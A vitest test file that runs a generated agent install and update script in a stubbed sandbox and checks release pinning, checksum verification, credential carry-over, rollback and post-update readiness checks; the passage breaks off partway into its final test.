import { spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import {
  chmodSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  rmSync,
  statSync,
  writeFileSync,
} from "node:fs";
import { homedir, tmpdir } from "node:os";
import path from "node:path";

/**
 * Exercises the generated install script end to end in a sandbox.
 *
 * `HOME` points at a temporary directory and `PATH` starts with stubs for
 * `curl`, `npm`, and the service manager, so a test never reaches the network,
 * never installs a launchd or systemd service, and never touches the real
 * `~/.runner-center`.
 *
 * @vitest-environment node
 *
 * The suite spawns bash and reads the filesystem, so it needs the real Node
 * runtime rather than the edge-runtime default the convex-test suites use.
 */
import { afterAll, afterEach, describe, expect, it } from "vitest";

import {
  AGENT_RELEASE,
  CONTROLLER_TARGETS,
  controllerAssetName,
  INFRA_AGENT_TARGETS,
  infraAgentAssetName,
  type AgentRelease,
} from "../convex/agentRelease.ts";
import { CONTROLLER_UNIT_B64, CONTROLLER_UNIT_SHA256 } from "../convex/controllerUnit.generated.ts";
import { renderInstallScript } from "../convex/installScript.ts";
import {
  FIRECRACKER_HOST_PROVISIONER_B64,
  FIRECRACKER_HOST_PROVISIONER_SHA256,
  FIRECRACKER_RUNTIME_UNIT_B64,
  FIRECRACKER_RUNTIME_UNIT_SHA256,
} from "../convex/provisionerFirecrackerHost.generated.ts";
import { resolveSiteUrl } from "../convex/siteUrl.ts";

const SITE_URL = "https://example.convex.site";
const TEST_REPO = "runner-center-tests/runner-center";
const MACHINE_TOKEN = "a".repeat(32);
const SERVICE_KIND = process.platform === "darwin" ? "launchd" : "systemd";

const sandboxes: string[] = [];

afterAll(() => {
  for (const directory of sandboxes) {
    rmSync(directory, { recursive: true, force: true });
  }
});

function writeExecutable(filePath: string, contents: string) {
  writeFileSync(filePath, contents);
  chmodSync(filePath, 0o755);
}

function siteUrlAssignments(script: string) {
  return [...script.matchAll(/^SITE_URL='([^']*)'$/gm)].map((match) => match[1]);
}

/** A stub that answers only the URLs a test registers, and logs every request. */
const CURL_STUB = `#!/usr/bin/env bash
out=""
want_status=0
url=""
while [ "$#" -gt 0 ]; do
  case "$1" in
    -o) out=$2; shift 2 ;;
    -w) want_status=1; shift 2 ;;
    -H|--data|--max-time) shift 2 ;;
    -*) shift ;;
    *) url=$1; shift ;;
  esac
done
printf '%s\\n' "$url" >> "$RC_TEST_CURL_LOG"
entry=$(awk -F '|' -v u="$url" '$1 == u { print $2 "|" $3; exit }' "$RC_TEST_ROUTES")
if [ -z "$entry" ]; then
  if [ "$want_status" -eq 1 ]; then printf '404'; fi
  exit 22
fi
status=$(printf '%s' "$entry" | cut -d '|' -f 1)
body=$(printf '%s' "$entry" | cut -d '|' -f 2)
if [ -n "$out" ]; then cp "$body" "$out"; else cat "$body"; fi
if [ "$want_status" -eq 1 ]; then printf '%s' "$status"; fi
exit 0
`;

const NPM_STUB = `#!/usr/bin/env bash
printf '%s\\n' "$*" >> "$RC_TEST_NPM_LOG"
if [ "$RC_TEST_NPM_FAIL" = "1" ]; then
  printf 'npm stub failure\\n' >&2
  exit 1
fi
if [ "$1" = "ci" ]; then
  mkdir -p node_modules
  printf 'installed\\n' > node_modules/.installed
fi
exit 0
`;

/**
 * Both service managers "start" the agent by publishing its versioned readiness file. A started
 * version with a file in RC_TEST_READINESS_DIR then becomes what GET /agents/readiness answers,
 * which is how a test plays the control plane seeing the new, or the restored, Agent report. Each
 * start also logs the installed version, for serviceEvents.
 */
const SERVICE_STUB = `#!/usr/bin/env bash
printf '%s\\n' "$*" >> "$RC_TEST_SERVICE_LOG"
for arg in "$@"; do
  case "$arg" in
    kickstart|restart)
      version=$(node -p "require(process.env.HOME + '/.runner-center/agent/package.json').version")
      printf 'start %s\\n' "$version" >> "$RC_TEST_SERVICE_LOG"
      if [ "$RC_TEST_CONNECT" = "1" ]; then
        printf '%s\\n' "$version" > "$HOME/.runner-center/agent.ready"
        if [ -f "$RC_TEST_READINESS_DIR/$version.json" ]; then
          cp "$RC_TEST_READINESS_DIR/$version.json" "$RC_TEST_READINESS_DIR/current.json"
        fi
      fi
      ;;
  esac
done
exit 0
`;

/**
 * An unprivileged box. Every privileged step is refused, which keeps a test from writing under /etc
 * or a systemd unit on the machine running the suite.
 */
const SUDO_STUB = `#!/usr/bin/env bash
printf '%s\\n' "$*" >> "$RC_TEST_SUDO_LOG"
exit 1
`;

/**
 * A box where the operator *can* become root, with every privileged path redirected under
 * RC_TEST_SUDO_ROOT. Reaching the systemd branch is the only way to test it, and the redirection is
 * what keeps "reach it" from meaning "write /etc/systemd on the machine running the suite".
 */
const ROOT_SUDO_STUB = `#!/usr/bin/env bash
printf '%s\\n' "$*" >> "$RC_TEST_SUDO_LOG"
count=$#
while [ "$count" -gt 0 ]; do
  arg=$1
  shift
  case "$arg" in
    /etc/*|/run/systemd*|/usr/local/*) set -- "$@" "$RC_TEST_SUDO_ROOT$arg" ;;
    *) set -- "$@" "$arg" ;;
  esac
  count=$((count - 1))
done
exec "$@"
`;

type Sandbox = {
  root: string;
  home: string;
  rcHome: string;
  scriptPath: string;
  routesPath: string;
  curlLog: string;
  npmLog: string;
  fixtures: string;
  sudoRoot: string;
  /** Kills the script after this many milliseconds. */
  timeout?: number;
  /** How many times `run` ran the script here. */
  runs?: number;
};

function createSandbox(release: AgentRelease): Sandbox {
  const root = mkdtempSync(path.join(tmpdir(), "rc-install-"));
  sandboxes.push(root);
  const home = path.join(root, "home");
  const binDir = path.join(root, "bin");
  const fixtures = path.join(root, "fixtures");
  for (const directory of [home, binDir, fixtures]) {
    mkdirSync(directory, { recursive: true });
  }
  expect(home, "the sandbox must not be the real home directory").not.toBe(homedir());

  writeExecutable(
    path.join(binDir, "node"),
    `#!/usr/bin/env bash\nexec ${process.execPath} "$@"\n`,
  );
  writeExecutable(path.join(binDir, "npm"), NPM_STUB);
  writeExecutable(path.join(binDir, "curl"), CURL_STUB);
  writeExecutable(path.join(binDir, "launchctl"), SERVICE_STUB);
  writeExecutable(path.join(binDir, "systemctl"), SERVICE_STUB);
  writeExecutable(path.join(binDir, "sudo"), SUDO_STUB);

  const scriptPath = path.join(root, "install.sh");
  writeFileSync(scriptPath, renderInstallScript(SITE_URL, release));

  const routesPath = path.join(root, "routes");
  writeFileSync(routesPath, "");

  return {
    root,
    home,
    rcHome: path.join(home, ".runner-center"),
    scriptPath,
    routesPath,
    curlLog: path.join(root, "curl.log"),
    npmLog: path.join(root, "npm.log"),
    fixtures,
    sudoRoot: path.join(root, "root"),
  };
}

/**
 * Let this sandbox's installer succeed at being root. /etc/systemd/system is created because every
 * box that has systemd already has it.
 */
function grantRoot(sandbox: Sandbox) {
  writeExecutable(path.join(sandbox.root, "bin", "sudo"), ROOT_SUDO_STUB);
  mkdirSync(path.join(sandbox.sudoRoot, "run", "systemd", "system"), { recursive: true });
  mkdirSync(path.join(sandbox.sudoRoot, "etc", "systemd", "system"), { recursive: true });
}

/** Re-render the script, e.g. once a published archive's checksum is known. */
function repin(sandbox: Sandbox, release: AgentRelease) {
  writeFileSync(sandbox.scriptPath, renderInstallScript(SITE_URL, release));
}

function route(sandbox: Sandbox, url: string, filePath: string, status = 200) {
  const existing = readFileSync(sandbox.routesPath, "utf8");
  writeFileSync(sandbox.routesPath, `${existing}${url}|${status}|${filePath}\n`);
}

/** Build a release archive shaped like the real one, plus its checksum sidecar. */
function publishRelease(
  sandbox: Sandbox,
  release: AgentRelease,
  marker: string,
  assetPrefix: "erainfra-agent" | "runner-center-agent" = "erainfra-agent",
) {
  const stage = path.join(sandbox.fixtures, `stage-${release.version}`, "agent");
  mkdirSync(path.join(stage, "dist"), { recursive: true });
  mkdirSync(path.join(stage, "provisioners"), { recursive: true });
  writeFileSync(path.join(stage, "dist", "index.js"), `// ${marker}\n`);
  writeFileSync(path.join(stage, "package.json"), `{"version":"${release.version}"}\n`);
  writeFileSync(path.join(stage, "package-lock.json"), '{"lockfileVersion":3}\n');
  writeFileSync(path.join(stage, "provisioners", "provision-linux.sh"), "#!/usr/bin/env bash\n");
  for (const architecture of ["x86_64", "arm64"]) {
    const runtime = path.join(stage, "runtime", `linux-${architecture}`, "runner-center-runtime");
    mkdirSync(path.dirname(runtime), { recursive: true });
    writeExecutable(runtime, "#!/usr/bin/env bash\nexit 0\n");
  }

  const assetName = `${assetPrefix}-${release.version}.tar.gz`;
  const archivePath = path.join(sandbox.fixtures, assetName);
  const tar = spawnSync("tar", ["-czf", archivePath, "-C", path.dirname(stage), "agent"]);
  expect(tar.status, tar.stderr?.toString()).toBe(0);

  const sha256 = createHash("sha256").update(readFileSync(archivePath)).digest("hex");
  const checksumPath = `${archivePath}.sha256`;
  writeFileSync(checksumPath, `${sha256}  ${assetName}\n`);

  const base = `https://github.com/${release.repo}/releases/download/v${release.version}`;
  route(sandbox, `${base}/${assetName}`, archivePath);
  route(sandbox, `${base}/${assetName}.sha256`, checksumPath);
  return { sha256, checksumPath, archivePath };
}

function publishRegistration(sandbox: Sandbox) {
  const responsePath = path.join(sandbox.fixtures, "register.json");
  writeFileSync(
    responsePath,
    JSON.stringify({ machineToken: MACHINE_TOKEN, convexUrl: "https://example.convex.cloud" }),
  );
  route(sandbox, `${SITE_URL}/agents/register`, responsePath);
}

/** One Profile row of GET /agents/readiness (workerApi.readiness). */
type ProfileReadiness = {
  profile: string;
  state: "preparing" | "ready" | "degraded" | "failed" | "unreported";
  checkedAt?: number;
  failedChecks?: string[];
  detail?: string;
};

/** The control plane's clock in the readiness answer the installer reads before the update. */
const CONTROL_PLANE_NOW = 1_800_000_000_000;
/** When the agent the update started reports, an hour after CONTROL_PLANE_NOW. */
const REPORTED_AFTER_RESTART = CONTROL_PLANE_NOW + 3_600_000;
/** When the agent a rollback restored reports, an hour after that. */
const REPORTED_AFTER_ROLLBACK = REPORTED_AFTER_RESTART + 3_600_000;

function readinessDir(sandbox: Sandbox) {
  return path.join(sandbox.root, "readiness");
}

/**
 * What GET /agents/readiness answers once the agent of `version` has started. The control plane's
 * clock reads the time of the latest report in it.
 */
function readinessAfterStart(sandbox: Sandbox, version: string, profiles: ProfileReadiness[]) {
  const now = Math.max(CONTROL_PLANE_NOW, ...profiles.map((row) => row.checkedAt ?? 0));
  writeFileSync(
    path.join(readinessDir(sandbox), `${version}.json`),
    JSON.stringify({ now, profiles }),
  );
}

/**
 * Pretend an older agent is already installed and running on this machine. `readiness` is what
 * the control plane answers for it before the update; null serves no readiness route at all.
 */
function seedExistingInstall(
  sandbox: Sandbox,
  version: string,
  marker: string,
  readiness: ProfileReadiness[] | null = [],
) {
  mkdirSync(readinessDir(sandbox), { recursive: true });
  if (readiness !== null) {
    const current = path.join(readinessDir(sandbox), "current.json");
    writeFileSync(current, JSON.stringify({ now: CONTROL_PLANE_NOW, profiles: readiness }));
    route(sandbox, `${SITE_URL}/agents/readiness`, current);
  }
  const agentDir = path.join(sandbox.rcHome, "agent");
  mkdirSync(path.join(agentDir, "dist"), { recursive: true });
  writeFileSync(path.join(agentDir, "dist", "index.js"), `// ${marker}\n`);
  writeFileSync(path.join(agentDir, "package.json"), `{"version":"${version}"}\n`);
  writeFileSync(
    path.join(agentDir, ".env"),
    `CONVEX_URL=https://example.convex.cloud\nMACHINE_TOKEN=${MACHINE_TOKEN}\n`,
  );
  writeFileSync(
    path.join(sandbox.rcHome, "install-meta"),
    [
      `SITE_URL=${SITE_URL}`,
      "NODE_BIN=/does/not/matter/node",
      "MACHINE_NAME=seeded-machine",
      `SERVICE_KIND=${SERVICE_KIND}`,
      `AGENT_VERSION=${version}`,
      "",
    ].join("\n"),
  );
  writeFileSync(path.join(sandbox.rcHome, "agent.log"), "");
}

type RunOptions = { connect?: boolean; npmFails?: boolean; env?: Record<string, string> };

function run(sandbox: Sandbox, args: readonly string[], options: RunOptions = {}) {
  sandbox.runs = (sandbox.runs ?? 0) + 1;
  const result = spawnSync("bash", [sandbox.scriptPath, ...args], spawnOptions(sandbox, options));
  // A script killed at its timeout has no exit status, which would pass for a failed install.
  if (result.error) throw result.error;
  return result;
}

function spawnOptions(sandbox: Sandbox, options: RunOptions = {}) {
  return {
    encoding: "utf8" as const,
    timeout: sandbox.timeout,
    env: {
      PATH: `${path.join(sandbox.root, "bin")}:/usr/bin:/bin:/usr/sbin:/sbin`,
      HOME: sandbox.home,
      RC_TEST_ROUTES: sandbox.routesPath,
      RC_TEST_CURL_LOG: sandbox.curlLog,
      RC_TEST_NPM_LOG: sandbox.npmLog,
      RC_TEST_SERVICE_LOG: path.join(sandbox.root, "service.log"),
      RC_TEST_NPM_FAIL: options.npmFails === true ? "1" : "0",
      RC_TEST_CONNECT: options.connect === false ? "0" : "1",
      RC_TEST_SUDO_LOG: path.join(sandbox.root, "sudo.log"),
      RC_TEST_SUDO_ROOT: sandbox.sudoRoot,
      RC_TEST_READINESS_DIR: readinessDir(sandbox),
      ...options.env,
    },
  };
}

/** Local seconds, a day behind the old reports, so an installer that trusts local time accepts them. */
const WORKER_CLOCK_START = CONTROL_PLANE_NOW / 1000 - 86_400;

/**
 * Replaces `sleep` with one that returns at once and logs its call, with the installed version if
 * there is one, next to the service manager's calls. `date +%s` becomes a clock that only those
 * sleeps advance. A loop that stops sleeping would never reach its deadline on that clock, so the
 * script gets a timeout.
 */
function recordSleeps(sandbox: Sandbox) {
  sandbox.timeout = 60_000;
  const bin = path.join(sandbox.root, "bin");
  writeExecutable(
    path.join(bin, "sleep"),
    `#!/usr/bin/env bash
version=$(sed -n 's/.*"version":"\\([^"]*\\)".*/\\1/p' "$HOME/.runner-center/agent/package.json" 2>/dev/null)
printf '%s\\n' "sleep $*\${version:+ on $version}" >> "$RC_TEST_SERVICE_LOG"
`,
  );
  writeExecutable(
    path.join(bin, "date"),
    `#!/usr/bin/env bash
[ "$*" = "+%s" ] || exec /bin/date "$@"
touch "$RC_TEST_SERVICE_LOG"
awk '$1 == "sleep" { slept += $2 } END { printf "%d\\n", ${WORKER_CLOCK_START} + slept }' "$RC_TEST_SERVICE_LOG"
`,
  );
}

/** The recorded waits and service starts in order, each with the version installed at the time. */
function serviceEvents(sandbox: Sandbox) {
  return readLog(path.join(sandbox.root, "service.log"))
    .split("\n")
    .filter((line) => /^(sleep|start) /.test(line));
}

function readLog(filePath: string) {
  return existsSync(filePath) ? readFileSync(filePath, "utf8") : "";
}

function agentMarker(sandbox: Sandbox, directory = "agent") {
  return readFileSync(path.join(sandbox.rcHome, directory, "dist", "index.js"), "utf8").trim();
}

function metaField(sandbox: Sandbox, key: string) {
  const meta = readFileSync(path.join(sandbox.rcHome, "install-meta"), "utf8");
  return meta
    .split("\n")
    .find((line) => line.startsWith(`${key}=`))
    ?.slice(key.length + 1);
}

const CURRENT: AgentRelease = {
  repo: TEST_REPO,
  version: "1.4.2",
  sha256: "",
  infraAgent: {},
  mesh: {},
  cacheService: {},
  controller: {},
};
const OLDER: AgentRelease = {
  repo: TEST_REPO,
  version: "1.3.0",
  sha256: "",
  infraAgent: {},
  mesh: {},
  cacheService: {},
  controller: {},
};

describe("install", () => {
  it("installs the immutable release asset this deployment pins", () => {
    const sandbox = createSandbox(CURRENT);
    const published = publishRelease(sandbox, CURRENT, "new agent");
    repin(sandbox, { ...CURRENT, sha256: published.sha256 });
    publishRegistration(sandbox);

    const result = run(sandbox, ["--token", "rcreg_test", "--name", "test-machine"]);
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);

    const requested = readLog(sandbox.curlLog);
    expect(requested).toMatch(
      /https:\/\/github\.com\/runner-center-tests\/runner-center\/releases\/download\/v1\.4\.2\/erainfra-agent-1\.4\.2\.tar\.gz$/m,
    );
    expect(requested).not.toMatch(/archive\/refs\/heads/);
    expect(agentMarker(sandbox)).toBe("// new agent");
    expect(metaField(sandbox, "AGENT_VERSION")).toBe("1.4.2");
    expect(readFileSync(path.join(sandbox.rcHome, "agent.ready"), "utf8")).toBe("1.4.2\n");
    expect(readFileSync(path.join(sandbox.rcHome, "agent", ".env"), "utf8")).toMatch(
      new RegExp(`MACHINE_TOKEN=${MACHINE_TOKEN}`),
    );
    for (const architecture of ["x86_64", "arm64"]) {
      const runtime = path.join(
        sandbox.rcHome,
        "agent",
        "runtime",
        `linux-${architecture}`,
        "runner-center-runtime",
      );
      expect(existsSync(runtime)).toBeTruthy();
      expect(statSync(runtime).mode & 0o111).not.toBe(0);
    }
  });

  it("falls back to the permanent legacy asset name for pre-rename releases", () => {
    const sandbox = createSandbox(CURRENT);
    publishRelease(sandbox, CURRENT, "legacy-named agent", "runner-center-agent");
    publishRegistration(sandbox);

    const result = run(sandbox, ["--token", "rcreg_test", "--name", "test-machine"]);
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);

    const requested = readLog(sandbox.curlLog);
    expect(requested).toMatch(
      /releases\/download\/v1\.4\.2\/erainfra-agent-1\.4\.2\.tar\.gz\n.*releases\/download\/v1\.4\.2\/runner-center-agent-1\.4\.2\.tar\.gz$/m,
    );
    expect(requested).toMatch(
      /releases\/download\/v1\.4\.2\/runner-center-agent-1\.4\.2\.tar\.gz\.sha256$/m,
    );
    expect(requested).not.toMatch(/erainfra-agent-1\.4\.2\.tar\.gz\.sha256/);
    expect(agentMarker(sandbox)).toBe("// legacy-named agent");
  });

  it("installs dependencies from the release lockfile with npm ci", () => {
    const sandbox = createSandbox(CURRENT);
    publishRelease(sandbox, CURRENT, "new agent");
    publishRegistration(sandbox);

    expect(run(sandbox, ["--token", "rcreg_test"]).status).toBe(0);
    expect(readLog(sandbox.npmLog)).toMatch(/^ci --omit=dev --no-audit --no-fund$/m);
    expect(
      existsSync(path.join(sandbox.rcHome, "agent", "node_modules", ".installed")),
    ).toBeTruthy();
  });
});

// These cases execute complete install/update shell sandboxes, just like the controller-role
// suite below. Give them the same budget: subprocess scheduling on a loaded two-core runner can
// exceed the 30-second unit-test default even when every assertion succeeds.
describe("update", { timeout: 120_000 }, () => {
  it("can replace the legacy CLI without corrupting its running shell", () => {
    const sandbox = createSandbox(CURRENT);
    publishRelease(sandbox, CURRENT, "new agent");
    seedExistingInstall(sandbox, "0.1.0", "legacy agent");
    route(sandbox, `${SITE_URL}/install`, sandbox.scriptPath);

    const legacyCli = path.join(import.meta.dirname, "fixtures", "legacy-rc-v0.sh");
    const rcPath = path.join(sandbox.rcHome, "bin", "rc");
    mkdirSync(path.dirname(rcPath), { recursive: true });
    writeExecutable(rcPath, readFileSync(legacyCli, "utf8"));

    const result = spawnSync("bash", [rcPath, "update"], spawnOptions(sandbox));
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);
    expect(result.stderr).not.toMatch(/syntax error|unexpected EOF/);
    expect(agentMarker(sandbox)).toBe("// new agent");
    expect(existsSync(rcPath)).toBeTruthy();
    expect(statSync(rcPath).mode & 0o111).not.toBe(0);
  });

  it("installs an older version when the operator supplies its independent checksum", () => {
    const sandbox = createSandbox(CURRENT);
    publishRelease(sandbox, CURRENT, "new agent");
    const older = publishRelease(sandbox, OLDER, "older agent");
    seedExistingInstall(sandbox, "1.4.2", "current agent");

    const result = run(sandbox, ["--update", "--version", "v1.3.0", "--sha256", older.sha256]);
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);

    const requested = readLog(sandbox.curlLog);
    expect(requested).toMatch(/releases\/download\/v1\.3\.0\/erainfra-agent-1\.3\.0\.tar\.gz$/m);
    expect(requested).not.toMatch(/erainfra-agent-1\.4\.2/);
    expect(agentMarker(sandbox)).toBe("// older agent");
    expect(metaField(sandbox, "AGENT_VERSION")).toBe("1.3.0");
  });

  it("refuses a historical release without an independently supplied checksum", () => {
    const sandbox = createSandbox(CURRENT);
    publishRelease(sandbox, OLDER, "older agent");
    seedExistingInstall(sandbox, "1.4.2", "current agent");

    const result = run(sandbox, ["--update", "--version", "v1.3.0"]);
    expect(result.status).not.toBe(0);
    expect(result.stderr).toMatch(/other than the deployment pin requires --sha256/);
    expect(readLog(sandbox.curlLog)).toBe("");
    expect(agentMarker(sandbox)).toBe("// current agent");
  });

  it("keeps the replaced installation so a bad release can be recovered", () => {
    const sandbox = createSandbox(CURRENT);
    publishRelease(sandbox, CURRENT, "new agent");
    seedExistingInstall(sandbox, "1.3.0", "older agent");

    expect(run(sandbox, ["--update"]).status).toBe(0);
    expect(agentMarker(sandbox)).toBe("// new agent");
    expect(agentMarker(sandbox, "agent.previous")).toBe("// older agent");
  });

  it("carries the machine credentials across the replacement", () => {
    const sandbox = createSandbox(CURRENT);
    publishRelease(sandbox, CURRENT, "new agent");
    seedExistingInstall(sandbox, "1.3.0", "older agent");

    expect(run(sandbox, ["--update"]).status).toBe(0);
    expect(readFileSync(path.join(sandbox.rcHome, "agent", ".env"), "utf8")).toMatch(
      new RegExp(`MACHINE_TOKEN=${MACHINE_TOKEN}`),
    );
  });

  it("refuses an update when no machine is registered yet", () => {
    const sandbox = createSandbox(CURRENT);
    publishRelease(sandbox, CURRENT, "new agent");

    const result = run(sandbox, ["--update"]);
    expect(result.status).not.toBe(0);
    expect(result.stderr).toMatch(/No existing EraInfra registration/);
  });

  it("rejects a version that is not a release version", () => {
    const sandbox = createSandbox(CURRENT);
    const result = run(sandbox, ["--update", "--version", "main"]);
    expect(result.status).not.toBe(0);
    expect(result.stderr).toMatch(/--version must be a release version/);
  });
});

describe("checksum verification", () => {
  it("stops before touching the running agent when the archive does not match", () => {
    const sandbox = createSandbox(CURRENT);
    const published = publishRelease(sandbox, CURRENT, "tampered agent");
    writeFileSync(published.checksumPath, `${"0".repeat(64)}  erainfra-agent-1.4.2.tar.gz\n`);
    seedExistingInstall(sandbox, "1.3.0", "older agent");

    const result = run(sandbox, ["--update"]);
    expect(result.status).not.toBe(0);
    expect(result.stderr).toMatch(/checksum verification failed/);
    expect(agentMarker(sandbox)).toBe("// older agent");
    expect(!existsSync(path.join(sandbox.rcHome, "agent.previous"))).toBeTruthy();
    expect(readLog(sandbox.npmLog)).toBe("");
  });

  it("rejects an archive that the release vouches for but this deployment does not", () => {
    const sandbox = createSandbox({ ...CURRENT, sha256: "b".repeat(64) });
    publishRelease(sandbox, CURRENT, "new agent");
    seedExistingInstall(sandbox, "1.3.0", "older agent");

    const result = run(sandbox, ["--update"]);
    expect(result.status).not.toBe(0);
    expect(result.stderr).toMatch(/pinned by this EraInfra deployment/);
    expect(agentMarker(sandbox)).toBe("// older agent");
  });

  it("accepts an archive that matches the checksum passed on the command line", () => {
    const sandbox = createSandbox(CURRENT);
    const published = publishRelease(sandbox, CURRENT, "new agent");
    seedExistingInstall(sandbox, "1.3.0", "older agent");
    rmSync(published.checksumPath);

    const result = run(sandbox, ["--update", "--sha256", published.sha256]);
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);
    expect(agentMarker(sandbox)).toBe("// new agent");
  });
});

describe("rollback", { timeout: 120_000 }, () => {
  // The wait is the behaviour under test: the script must give the new Action Runner Agent
  // its full 20 seconds to connect before it rolls back, and must not declare success early.
  it("restores the previous agent when the new one never connects", () => {
    const sandbox = createSandbox(CURRENT);
    publishRelease(sandbox, CURRENT, "new agent");
    seedExistingInstall(sandbox, OLDER.version, "older agent");
    // A previous process or version must never satisfy this rollout's probe.
    writeFileSync(path.join(sandbox.rcHome, "agent.ready"), `${CURRENT.version}\n`);
    recordSleeps(sandbox);

    const result = run(sandbox, ["--update"], { connect: false });
    expect(result.status).toBe(1);
    expect(result.stderr).toMatch(/rolled back to the previous installation/);
    // The new version starts, gets its 20 seconds, and only then does the old one start again.
    expect(serviceEvents(sandbox)).toEqual([
      `start ${CURRENT.version}`,
      ...Array.from({ length: 20 }, () => `sleep 1 on ${CURRENT.version}`),
      `start ${OLDER.version}`,
    ]);
    expect(agentMarker(sandbox)).toBe("// older agent");
    expect(!existsSync(path.join(sandbox.rcHome, "agent.previous"))).toBeTruthy();
    expect(metaField(sandbox, "AGENT_VERSION")).toBe(OLDER.version);
  });

  it("leaves the running agent in place when dependency installation fails", () => {
    const sandbox = createSandbox(CURRENT);
    publishRelease(sandbox, CURRENT, "new agent");
    seedExistingInstall(sandbox, "1.3.0", "older agent");

    const result = run(sandbox, ["--update"], { npmFails: true });

    expect(result.status).not.toBe(0);
    expect(agentMarker(sandbox)).toBe("// older agent");
    expect(!existsSync(path.join(sandbox.rcHome, "agent.previous"))).toBeTruthy();
  });
});

describe("update health check", { timeout: 120_000 }, () => {
  const SMALL = "erainfra-4vcpu-ubuntu-2404";
  const LARGE = "erainfra-16vcpu-ubuntu-2404";
  const BEFORE: ProfileReadiness[] = [
    { profile: SMALL, state: "ready", checkedAt: CONTROL_PLANE_NOW - 60_000, failedChecks: [] },
    { profile: LARGE, state: "ready", checkedAt: CONTROL_PLANE_NOW - 60_000, failedChecks: [] },
    {
      profile: "rc-e2e",
      state: "failed",
      checkedAt: CONTROL_PLANE_NOW - 60_000,
      failedChecks: ["image-release: not pinned"],
    },
  ];
  const fresh = (
    profile: string,
    state: ProfileReadiness["state"],
    checkedAt = REPORTED_AFTER_RESTART,
  ): ProfileReadiness => ({ profile, state, checkedAt, failedChecks: [] });
  const restored = (profile: string, state: ProfileReadiness["state"]) =>
    fresh(profile, state, REPORTED_AFTER_ROLLBACK);

  function updateFrom(before: ProfileReadiness[] | null) {
    const sandbox = createSandbox(CURRENT);
    publishRelease(sandbox, CURRENT, "new agent");
    seedExistingInstall(sandbox, OLDER.version, "older agent", before);
    // The restored agent reports every Profile ready again unless a test says otherwise.
    readinessAfterStart(sandbox, OLDER.version, [
      restored(SMALL, "ready"),
      restored(LARGE, "ready"),
    ]);
    return sandbox;
  }

  function expectRolledBack(sandbox: Sandbox) {
    expect(agentMarker(sandbox)).toBe("// older agent");
    expect(metaField(sandbox, "AGENT_VERSION")).toBe(OLDER.version);
    expect(existsSync(path.join(sandbox.rcHome, "agent.previous"))).toBe(false);
    // Started twice: the new agent, then the restored one.
    const restarts = readLog(path.join(sandbox.root, "service.log"))
      .split("\n")
      .filter((line) => /\b(kickstart|restart)\b/.test(line));
    expect(restarts).toHaveLength(2);
    expect(serviceEvents(sandbox).filter((line) => line.startsWith("start "))).toEqual([
      `start ${CURRENT.version}`,
      `start ${OLDER.version}`,
    ]);
  }

  it("rolls back an update whose new Agent reports a ready Profile degraded", () => {
    const sandbox = updateFrom(BEFORE);
    readinessAfterStart(sandbox, CURRENT.version, [
      fresh(SMALL, "ready"),
      {
        ...fresh(LARGE, "degraded"),
        failedChecks: ["warm-pool: warm pool owns 2 of 1 microVMs"],
        detail: "warm pool owns 2 of 1 microVMs",
      },
      fresh("rc-e2e", "failed"),
    ]);

    const result = run(sandbox, ["--update"]);
    expect(result.status, `${result.stdout}\n${result.stderr}`).not.toBe(0);
    expect(result.stderr).toMatch(
      new RegExp(`Profile ${LARGE} reported degraded: warm-pool: warm pool owns 2 of 1 microVMs`),
    );
    expect(result.stderr).toMatch(
      /Rolled back to 1\.3\.0, which reports every Profile ready again/,
    );
    expectRolledBack(sandbox);
  });

  it("keeps an update whose new Agent reports every ready Profile ready again", () => {
    const sandbox = updateFrom(BEFORE);
    readinessAfterStart(sandbox, CURRENT.version, [
      fresh(SMALL, "ready"),
      fresh(LARGE, "ready"),
      // Failed before the update, so it is not the new Agent's to fix.
      fresh("rc-e2e", "failed"),
    ]);

    const result = run(sandbox, ["--update"]);
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);
    expect(result.stdout).toMatch(
      /2 Profile\(s\) that were ready before the update are ready again/,
    );
    expect(agentMarker(sandbox)).toBe("// new agent");
    expect(agentMarker(sandbox, "agent.previous")).toBe("// older agent");
    expect(metaField(sandbox, "AGENT_VERSION")).toBe(CURRENT.version);
  });

  it("rolls back an update whose Profile is still preparing at the deadline", () => {
    const sandbox = updateFrom(BEFORE);
    recordSleeps(sandbox);
    readinessAfterStart(sandbox, CURRENT.version, [
      fresh(SMALL, "ready"),
      { ...fresh(LARGE, "preparing"), detail: "Checking firecracker and prewarming the image" },
    ]);

    const result = run(sandbox, ["--update", "--ready-timeout", "2"]);
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(1);
    expect(result.stderr).toMatch(
      new RegExp(
        `Profile ${LARGE} did not report ready within 2 seconds; it last reported preparing: Checking firecracker`,
      ),
    );
    expect(serviceEvents(sandbox)).toEqual([
      `start ${CURRENT.version}`,
      `sleep 2 on ${CURRENT.version}`,
      `start ${OLDER.version}`,
    ]);
    expectRolledBack(sandbox);
  });

  it("does not count a ready report from before the restart", () => {
    const sandbox = updateFrom(BEFORE);
    recordSleeps(sandbox);
    // The control plane never hears from the new Agent: it still holds the old reports.

    const result = run(sandbox, ["--update", "--ready-timeout", "2"]);
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(1);
    expect(result.stderr).toMatch(
      new RegExp(
        `Profile ${SMALL} did not report ready within 2 seconds; it has not reported since the Agent restarted`,
      ),
    );
    expect(serviceEvents(sandbox)).toEqual([
      `start ${CURRENT.version}`,
      `sleep 2 on ${CURRENT.version}`,
      `start ${OLDER.version}`,
    ]);
    expectRolledBack(sandbox);
  });

  it("says so when the restored Agent does not report ready either", () => {
    const sandbox = updateFrom(BEFORE);
    readinessAfterStart(sandbox, CURRENT.version, [
      fresh(SMALL, "degraded"),
      fresh(LARGE, "ready"),
    ]);
    readinessAfterStart(sandbox, OLDER.version, [
      restored(SMALL, "degraded"),
      restored(LARGE, "ready"),
    ]);

    const result = run(sandbox, ["--update", "--ready-timeout", "2"]);
    expect(result.status).not.toBe(0);
    expect(result.stderr).toMatch(new RegExp(`Profile ${SMALL} reported degraded`));
    expect(result.stderr).toMatch(/Rolled back to 1\.3\.0, but it has not reported ready either/);
    expectRolledBack(sandbox);
  });

  it("keeps an update on a Worker that had no ready Profile, as before", () => {
